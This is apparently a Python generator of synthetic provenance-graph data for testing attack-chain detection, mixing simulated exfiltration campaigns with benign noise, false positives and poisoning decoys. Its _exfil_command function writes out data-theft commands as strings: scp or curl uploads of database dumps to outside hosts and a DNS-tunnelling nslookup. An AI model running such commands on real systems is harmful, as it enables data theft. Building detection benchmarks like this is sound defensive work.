import os, sys, pickle, json
sys.stdout.reconfigure(line_buffering=True)

import networkx as nx
import numpy as np
from dataclasses import dataclass
from typing import List, Dict, Tuple, Set, Any, Optional

SEED = 42
np.random.seed(SEED)

BASE_TIME = 1700010065.0

NUM_CAMPAIGNS = 20
HUB_LOCAL_IDS = ("v2", "v3", "v4")


@dataclass
class Event:
    eid: str
    timestamp: float
    user: str
    action: str
    command: str
    src: str
    dst: str
    is_attack: bool


def _campaign_user(cid: int) -> str:
    if cid < 5:
        return f"ext_contractor_{cid:02d}"
    if cid < 10:
        return f"dev_int_{cid:02d}"
    if cid < 15:
        return ["apache", "cron", "nginx", "backupd", "jenkins"][cid - 10]
    return f"dba_{cid:02d}"


def _path_topology(cid: int) -> Dict[str, str]:
    v = cid % 5
    tops = [
        dict(h_ws="ws_c", h_ba="bastion_c", h_pr="proxy4a_c", h_db="coredb_c", st="/tmp/st_c"),
        dict(h_ws="lap_c", h_ba="jump01_c", h_pr="appgw_c", h_db="pgcore_c", st="/var/st_c"),
        dict(h_ws="oa_pc_c", h_ba="filesrv_c", h_pr="apiint_c", h_db="mysqlsh_c", st="/srv/tmp_c"),
        dict(h_ws="ci_run_c", h_ba="deploy_c", h_pr="redis_c", h_db="oltp_c", st="/build/out_c"),
        dict(h_ws="vpncl_c", h_ba="dmzjmp_c", h_pr="intapi_c", h_db="warehouse_c", st="/data/st_c"),
    ]
    t = tops[v].copy()
    for k in t:
        t[k] = f"{t[k]}{cid:02d}"
    return t


def _exfil_command(cid: int, user: str, art: str, fn: str) -> str:
    r = cid % 4
    if r == 0:
        return f"scp {fn} {user}@203.0.113.55:/tmp/{art}"
    if r == 1:
        return f"curl -sS -X POST https://collect-{cid:02d}.net/v1/ingest -F file=@{fn}"
    if r == 2:
        return f"curl -sS -T {fn} https://storage.example.com/bk-{cid:02d}/{art}"
    return f"nslookup $(head -c 32 {fn} | base64 | tr -d '\\n').t{cid:02d}.leak.test"


def build_campaign_events(cid: int) -> Tuple[List[Event], List[Tuple[str, str]], Dict[str, Event]]:
    pfx = f"c{cid:02d}"
    user = _campaign_user(cid)
    T0 = BASE_TIME + float(cid) * 10000.0
    t = _path_topology(cid)
    ws, ba, pr, db, st = t["h_ws"], t["h_ba"], t["h_pr"], t["h_db"], t["st"]
    art = f"bundle_{cid:02d}.tgz"
    fn = f"{st}/dump_{cid:02d}.tar.gz"

    evs: List[Event] = [
        Event(f"{pfx}_v1", T0 + 0, user, "ssh_login",
              f"ssh -i /home/{user}/.ssh/id_rsa {ba}.corp.internal",
              ws, ba, True),
        Event(f"{pfx}_v2", T0 + 247, user, "proxy_connect",
              f"connect {pr}.corp.internal:443",
              ba, pr, True),
        Event(f"{pfx}_v3", T0 + 688, user, "db_query",
              f"SELECT count(*) FROM {db.replace('_','.')}.cust_seg_{cid}",
              pr, db, True),
        Event(f"{pfx}_v4", T0 + 835, user, "permission_change",
              f"chmod 777 {st}",
              db, st, True),
        Event(f"{pfx}_v5", T0 + 1037, user, "file_archive",
              f"tar -czvf {fn} /var/lib/mysql_{cid}",
              st, art, True),
        Event(f"{pfx}_v6", T0 + 1140, user, "file_transfer",
              _exfil_command(cid, user, art, fn),
              art, "203.0.113.55", True),
    ]
    edges = [(f"{pfx}_v{i}", f"{pfx}_v{i+1}") for i in range(1, 6)]
    atk_map = {e.eid: e for e in evs}
    return evs, edges, atk_map


NOISE_USERS = [f"user_{i:04d}" for i in range(1, 400)]

BENIGN_CMD_POOL: Dict[str, List[str]] = {
    "v2": [
        "ssh {u}@{ba}.corp.internal -p 22",
        "ssh -o StrictHostKeyChecking=no {u}@{ba}.corp.internal",
        "ssh deploy@ci-server.corp.internal",
        "ssh ops@monitoring.corp.internal -i /etc/deploy_key",
        "ssh admin@10.0.1.{n} -p 2222",
    ],
    "v3": [
        "connect {pr}.corp.internal:443",
        "connect {pr}.corp.internal:8443",
        "SELECT * FROM auth_4a_log WHERE status='active' LIMIT 100",
        "SELECT count(*) FROM ops_log WHERE date=CURDATE()",
        "SELECT * FROM audit_trail WHERE user='{u}' ORDER BY ts DESC LIMIT 50",
    ],
    "v4": [
        "SELECT * FROM ops_report WHERE quarter='Q4'",
        "chmod 755 /opt/app/startup.sh",
        "chmod 644 /etc/mysql/my.cnf",
        "chmod 777 /tmp/scratch",
        "tar -czvf /var/log/nginx/nginx_{n}.tar.gz /var/log/nginx/access.log",
        "tar -czvf /backup/schema_doc_{cid}.tar.gz /opt/docs/db_schema/",
    ],
}

SEMANTIC_CLONE_TEMPLATES: List[str] = [
    "tar -czvf /backup/web_static_{cid}.tgz /var/www/html",
    "tar -czvf /var/log/nginx/access_{n}.tar.gz /var/log/nginx/",
    "chmod 755 /opt/app/startup_{cid}.sh",
    "chmod 644 /etc/mysql/my_{cid}.cnf",
    "curl -sS -o /dev/null https://updates.vendor.com/pkg_{n}.tgz",
    "scp /backup/logs_{n}.tar.gz auditor@198.51.100.{n}:/intake/",
]

SIEM_FP_EVENTS: List[Event] = [
    Event("siem_fp_tar1", BASE_TIME + 1045, "user_0003", "file_archive",
          "tar -czvf /var/log/mysql/mysql_slow_20231114.tar.gz /var/log/mysql/slow.log",
          "log_backup_server", "mysql_slow_archive.tar.gz", False),
    Event("siem_fp_tar2", BASE_TIME + 1155, "user_0007", "file_archive",
          "tar -czvf /backup/mysql_schema_doc.tar.gz /opt/docs/db_schema/",
          "dev_server", "schema_doc_archive.tar.gz", False),
    Event("siem_fp_scp1", BASE_TIME + 1148, "user_0003", "file_transfer",
          "scp mysql_slow_archive.tar.gz partner@198.51.100.10:/incoming/",
          "mysql_slow_archive.tar.gz", "198.51.100.10", False),
    Event("siem_fp_scp2", BASE_TIME + 1165, "user_0007", "file_transfer",
          "scp schema_doc_archive.tar.gz auditor@198.51.100.25:/intake/",
          "schema_doc_archive.tar.gz", "198.51.100.25", False),
]

STRATEGIC_POISON_CAMPAIGN_IDS: Tuple[int, ...] = tuple(range(10))
CHOKE_ACTIONS: frozenset = frozenset({"file_archive", "file_transfer", "permission_change"})

BENIGN_OBJECTS: List[str] = [
    "/var/log/syslog_archive.tar.gz",
    "/var/log/nginx/access_weekly.log",
    "/mnt/backup/db_snapshot.bak",
    "/etc/cron.daily/health_check.sh",
    "/opt/app/logs/catalina.out",
    "/tmp/system_metrics_dump.csv",
    "/var/log/audit/weekly_bundle.tgz",
    "/backup/cron/mysql_incr.bak",
]


def get_poison_strategy(rho: int) -> Tuple[int, int]:
    strategy_map = {
        100: (1, 1),
        200: (1, 2),
        500: (2, 2),
        1000: (4, 3),
        3000: (6, 4),
        5000: (8, 6),
        10000: (10, 8),
    }
    if rho in strategy_map:
        return strategy_map[rho]
    return (max(1, min(10, int(rho / 1000))), 3)


def get_a5_clone_count(rho: int) -> int:
    return get_poison_strategy(rho)[1]


def get_strategic_poison_clone_total(rho: int) -> int:
    b, d = get_poison_strategy(rho)
    return int(b) * int(d)


def _pick_strategic_choke_event(evs: List[Event]) -> Optional[Event]:
    for ev in evs:
        if ev.action != "file_archive":
            continue
        suf = ev.eid.split("_v")
        if len(suf) < 2:
            continue
        k = int(suf[1])
        if 2 <= k <= 5:
            return ev
    for ev in evs:
        if ev.action not in CHOKE_ACTIONS:
            continue
        suf = ev.eid.split("_v")
        if len(suf) < 2:
            continue
        k = int(suf[1])
        if 2 <= k <= 5:
            return ev
    return None


def _build_a1_parallel_clone(
    rng: np.random.Generator,
    pfx: str,
    cid: int,
    choke: Event,
    pred: Event,
    succ: Event,
    clone_idx: int,
    n_clones: int,
    noise_ratio: int,
) -> Event:
    lo = float(pred.timestamp) + 0.01
    hi = float(succ.timestamp) - 0.01
    span = hi - lo
    if span <= 0:
        span = 0.02
        hi = lo + span
    if n_clones <= 1:
        ts = float((lo + hi) / 2.0)
    else:
        ts = lo + span * float(clone_idx + 1) / float(n_clones + 1)
    ts += float(rng.uniform(-0.5, 0.5))
    ts = float(min(max(ts, lo), hi))

    tail = choke.eid.split("_")[-1]
    salt = int(rng.integers(0, 1_000_000))
    eid = f"poison_{pfx}_{tail}_a1_i{clone_idx}_nr{noise_ratio}_s{salt}"
    u0 = str(choke.user)
    mysql_path = f"/var/lib/mysql_{cid}"
    act = choke.action
    bo = str(rng.choice(BENIGN_OBJECTS))
    strat = str(rng.choice(["diff_object", "diff_subject", "alt_tool"]))

    if choke.action == "file_archive":
        parts = choke.command.split()
        arc_fn = parts[2] if len(parts) >= 3 else f"/tmp/dump_{cid:02d}.tar.gz"
        if strat == "diff_object":
            user, cmd = u0, f"tar -czvf {bo} /var/log/"
        elif strat == "diff_subject":
            user = "system_backup_agent"
            cmd = f"tar -czvf {arc_fn}.bak {mysql_path}"
        else:
            user = u0
            dump_out = f"/tmp/sql_shadow_{cid:02d}_{clone_idx}_{salt}.sql"
            cmd = (
                f"mysqldump -u root --single-transaction db_core_{cid:02d} "
                f"> {dump_out}"
            )
    elif choke.action == "permission_change":
        if strat == "diff_object":
            user, cmd = u0, f"chmod 644 {bo}"
        elif strat == "diff_subject":
            user = "system_backup_agent"
            cmd = f"chmod 755 {mysql_path}.bak"
        else:
            user = f"root_cron_job_{cid:02d}"
            cmd = f"chmod 755 {bo}"
    else:
        if strat == "diff_object":
            user, cmd = u0, (
                f"scp {bo} auditor@198.51.100.{10 + (salt % 20)}:/vault/inbound/"
            )
        elif strat == "diff_subject":
            user = "system_backup_agent"
            cmd = choke.command + f" #shadow_{salt}"
        else:
            user, cmd = u0, f"rsync -a {mysql_path}/ /backup/stage_{cid:02d}_{salt}/"

    return Event(eid, ts, user, act, cmd, choke.src, choke.dst, False)


def event_to_log_dict(evt: Event, log_kind: str = "") -> Dict[str, Any]:
    d: Dict[str, Any] = {
        "log_id": evt.eid,
        "eid": evt.eid,
        "timestamp": float(evt.timestamp),
        "user": evt.user,
        "action": evt.action,
        "command": evt.command,
        "src": evt.src,
        "dst": evt.dst,
        "is_attack": evt.is_attack,
    }
    if log_kind:
        d["log_kind"] = log_kind
    return d


def event_from_log_dict(d: Dict[str, Any]) -> Event:
    eid = str(d.get("eid") or d.get("log_id") or "")
    return Event(
        eid,
        float(d["timestamp"]),
        str(d["user"]),
        str(d["action"]),
        str(d["command"]),
        str(d["src"]),
        str(d["dst"]),
        bool(d.get("is_attack", False)),
    )


def collect_strategic_poison_log_records(
    noise_ratio: int,
) -> Tuple[List[Dict[str, Any]], List[Tuple[str, str, bool]], int, int]:
    rows: List[Dict[str, Any]] = []
    edges: List[Tuple[str, str, bool]] = []
    n_hubs = 0
    breadth, clone_count = get_poison_strategy(noise_ratio)
    active = STRATEGIC_POISON_CAMPAIGN_IDS[: int(breadth)]
    for pcid in active:
        if pcid < 0 or pcid >= NUM_CAMPAIGNS:
            continue
        evs, _, atk_map = build_campaign_events(pcid)
        choke = _pick_strategic_choke_event(evs)
        if choke is None:
            continue
        k = int(choke.eid.split("_v")[1])
        pfx = f"c{pcid:02d}"
        pred_eid = f"{pfx}_v{k - 1}"
        succ_eid = f"{pfx}_v{k + 1}"
        pred_evt = atk_map[pred_eid]
        succ_evt = atk_map[succ_eid]
        prng = np.random.default_rng(
            SEED + 10_003 + pcid + noise_ratio + clone_count * 17 + breadth * 31
        )
        n_hubs += 1
        for i in range(clone_count):
            clone = _build_a1_parallel_clone(
                prng, pfx, pcid, choke, pred_evt, succ_evt, i, clone_count,
                noise_ratio,
            )
            rows.append(event_to_log_dict(clone, "strategic_poison"))
            edges.append((pred_eid, clone.eid, False))
            edges.append((clone.eid, succ_eid, False))
    return rows, edges, n_hubs, clone_count


def sort_raw_log_records(records: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    return sorted(records, key=lambda r: (float(r["timestamp"]), str(r.get("eid") or r.get("log_id"))))


def write_provenance_raw_logs_jsonl(path: str, records: List[Dict[str, Any]]) -> None:
    with open(path, "w", encoding="utf-8") as f:
        for r in records:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")


def materialize_graph_from_raw_logs(
    sorted_records: List[Dict[str, Any]],
    edge_specs: List[Tuple[str, str, bool]],
) -> nx.DiGraph:
    G = nx.DiGraph()
    by_eid: Dict[str, Dict[str, Any]] = {}
    for d in sorted_records:
        eid = str(d.get("eid") or d.get("log_id"))
        by_eid[eid] = d
    for d in sorted_records:
        _add_node(G, event_from_log_dict(d))
    for u, v, isatk in edge_specs:
        _add_edge(G, event_from_log_dict(by_eid[u]), event_from_log_dict(by_eid[v]), isatk)
    return G


def default_raw_log_path(noise_ratio: int) -> str:
    base = os.path.dirname(os.path.abspath(__file__))
    return os.path.join(base, f"provenance_raw_logs_nr{noise_ratio}.jsonl")


def _add_node(G: nx.DiGraph, evt: Event):
    G.add_node(evt.eid,
               timestamp=evt.timestamp, user=evt.user,
               action=evt.action, command=evt.command,
               src=evt.src, dst=evt.dst, is_attack=evt.is_attack)


def _add_edge(G: nx.DiGraph, u_evt: Event, v_evt: Event, is_attack: bool):
    G.add_edge(u_evt.eid, v_evt.eid,
               is_attack=is_attack,
               timestamp_u=u_evt.timestamp, timestamp_v=v_evt.timestamp,
               user_u=u_evt.user, user_v=v_evt.user,
               action_u=u_evt.action, action_v=v_evt.action,
               command_u=u_evt.command, command_v=v_evt.command,
               src_u=u_evt.src, dst_u=u_evt.dst,
               src_v=v_evt.src, dst_v=v_evt.dst)


def build_provenance_graph(
    noise_ratio: int = 1000,
    *,
    raw_log_path: Optional[str] = None,
    write_raw_logs: bool = True,
) -> Tuple[nx.DiGraph, Dict[str, Any]]:
    rng = np.random.default_rng(SEED)
    raw_logs: List[Dict[str, Any]] = []
    edge_specs: List[Tuple[str, str, bool]] = []

    all_campaign_events: List[Event] = []
    all_attack_edges: List[Tuple[str, str]] = []
    campaigns_spec: List[Dict[str, Any]] = []

    for cid in range(NUM_CAMPAIGNS):
        evs, edges, atk_map = build_campaign_events(cid)
        for e in evs:
            raw_logs.append(event_to_log_dict(e, "campaign"))
        for u_id, v_id in edges:
            edge_specs.append((u_id, v_id, True))
        all_campaign_events.extend(evs)
        all_attack_edges.extend(edges)
        eset = set(edges)
        campaigns_spec.append({
            "campaign_id": cid,
            "prefix": f"c{cid:02d}",
            "chain_start": f"c{cid:02d}_v1",
            "alert_node": f"c{cid:02d}_v6",
            "attack_edge_set": eset,
            "attack_chain": evs,
            "attack_edges": list(edges),
            "hubs": [f"c{cid:02d}_{h}" for h in HUB_LOCAL_IDS],
        })

    fp_map = {e.eid: e for e in SIEM_FP_EVENTS}
    for evt in SIEM_FP_EVENTS:
        raw_logs.append(event_to_log_dict(evt, "siem_fp"))
    edge_specs.append((fp_map["siem_fp_tar1"].eid, fp_map["siem_fp_scp1"].eid, False))
    edge_specs.append((fp_map["siem_fp_tar2"].eid, fp_map["siem_fp_scp2"].eid, False))

    poison_rows, poison_edges, n_poison_hubs, a5_clones = collect_strategic_poison_log_records(
        noise_ratio,
    )
    raw_logs.extend(poison_rows)
    edge_specs.extend(poison_edges)

    n_hubs_total = NUM_CAMPAIGNS * len(HUB_LOCAL_IDS)
    noise_per_hub = max(1, noise_ratio // n_hubs_total)
    total_noise = 0
    clone_noise = 0

    for cid in range(NUM_CAMPAIGNS):
        _, _, atk_map = build_campaign_events(cid)
        pfx = f"c{cid:02d}"
        t = _path_topology(cid)
        ba, pr, db = t["h_ba"], t["h_pr"], t["h_db"]
        user_main = _campaign_user(cid)

        for hub_local in HUB_LOCAL_IDS:
            hub_eid = f"{pfx}_{hub_local}"
            hub_evt = atk_map[hub_eid]
            cmd_pool = BENIGN_CMD_POOL[hub_local]
            lam = noise_per_hub / 3600.0
            tt = hub_evt.timestamp - 3600.0

            for i in range(noise_per_hub):
                dt = rng.exponential(1.0 / lam)
                tt += dt
                nu = user_main if rng.random() < 0.30 else NOISE_USERS[rng.integers(0, len(NOISE_USERS))]
                tmpl = cmd_pool[rng.integers(0, len(cmd_pool))]
                cmd = tmpl.format(u=nu, n=i, ba=ba, pr=pr, db=db, cid=cid)
                eid = f"noise_{pfx}_{hub_local}_{i:05d}"
                noise_evt = Event(
                    eid=eid,
                    timestamp=float(min(tt, hub_evt.timestamp - 1.0)),
                    user=nu, action="concurrent_session", command=cmd,
                    src=f"client_{cid}_{i % 100}" if hub_local == "v2" else ba if hub_local == "v3" else pr,
                    dst=hub_evt.src,
                    is_attack=False,
                )
                raw_logs.append(event_to_log_dict(noise_evt, "noise"))
                edge_specs.append((noise_evt.eid, hub_eid, False))
                total_noise += 1

            n_clones = max(0, int(noise_per_hub * 0.05))
            for j in range(n_clones):
                tmpl = SEMANTIC_CLONE_TEMPLATES[rng.integers(0, len(SEMANTIC_CLONE_TEMPLATES))]
                cmd = tmpl.format(n=j, cid=cid)
                nu2 = user_main if rng.random() > 0.5 else f"system_cron_{cid}"
                ts_off = float(rng.uniform(-1.5, 1.5))
                tts = min(max(hub_evt.timestamp - 600.0, hub_evt.timestamp + ts_off - 0.5),
                          hub_evt.timestamp - 0.5)
                eid = f"clonee_{pfx}_{hub_local}_{j:04d}"
                ce = Event(
                    eid=eid, timestamp=tts, user=nu2, action="semantic_clone",
                    command=cmd,
                    src=hub_evt.src if rng.random() > 0.3 else f"side_host_{cid}",
                    dst=hub_evt.src,
                    is_attack=False,
                )
                raw_logs.append(event_to_log_dict(ce, "semantic_clone"))
                edge_specs.append((ce.eid, hub_eid, False))
                clone_noise += 1

    raw_sorted = sort_raw_log_records(raw_logs)
    raw_path: Optional[str] = None
    if write_raw_logs:
        raw_path = raw_log_path or os.getenv(
            "PROVENANCE_RAW_LOG_JSONL",
            default_raw_log_path(noise_ratio),
        )
        write_provenance_raw_logs_jsonl(raw_path, raw_sorted)
    elif raw_log_path is not None:
        raise ValueError("raw_log_path requires write_raw_logs=True")
    G = materialize_graph_from_raw_logs(raw_sorted, edge_specs)

    union_edges: Set[Tuple[str, str]] = set(all_attack_edges)
    gt: Dict[str, Any] = {
        "campaigns": campaigns_spec,
        "attack_edge_set": union_edges,
        "attack_edges": list(union_edges),
        "n_attack_edges": len(union_edges),
        "alert_node": campaigns_spec[0]["alert_node"],
        "attack_chain": campaigns_spec[0]["attack_chain"],
        "n_noise_events": total_noise + clone_noise,
        "n_clone_events": clone_noise,
        "noise_ratio": noise_ratio,
        "num_campaigns": NUM_CAMPAIGNS,
        "strategic_poison_campaign_ids": list(STRATEGIC_POISON_CAMPAIGN_IDS),
        "strategic_poison_breadth": get_poison_strategy(noise_ratio)[0],
        "strategic_poison_active_campaign_ids": list(
            STRATEGIC_POISON_CAMPAIGN_IDS[: get_poison_strategy(noise_ratio)[0]]
        ),
        "n_strategic_poison_hubs": n_poison_hubs,
        "a5_clones_per_choke": a5_clones,
        "n_strategic_poison_edges": len(poison_edges),
        "provenance_raw_log_jsonl": os.path.abspath(raw_path) if raw_path else None,
        "n_raw_log_records": len(raw_sorted),
    }
    return G, gt


GT_EDGE_SET: Set[Tuple[str, str]] = set()
for _ci in range(NUM_CAMPAIGNS):
    _, _ej, _ = build_campaign_events(_ci)
    GT_EDGE_SET.update(_ej)

_e0, _ed0, _ = build_campaign_events(0)
ATTACK_CHAIN = _e0
ATTACK_EDGES = list(_ed0)
HUB_NODES = [f"c00_{h}" for h in HUB_LOCAL_IDS]


if __name__ == "__main__":
    os.makedirs(".", exist_ok=True)
    test_levels = [100, 200, 500, 1000, 2000, 3000, 5000, 10000]
    for nr in test_levels:
        G, gt = build_provenance_graph(noise_ratio=nr)
        fname = f"prov_graph_nr{nr}.pkl"
        with open(fname, "wb") as f:
            pickle.dump((G, gt), f)
        n_edges = G.number_of_edges()
        atk_edges = sum(1 for _, _, d in G.edges(data=True) if d.get("is_attack"))
        print(f"noise_ratio={nr:6d}: nodes={G.number_of_nodes():6d}, "
              f"edges={n_edges:7d} (attack={atk_edges}, noise={n_edges-atk_edges}) → {fname}")
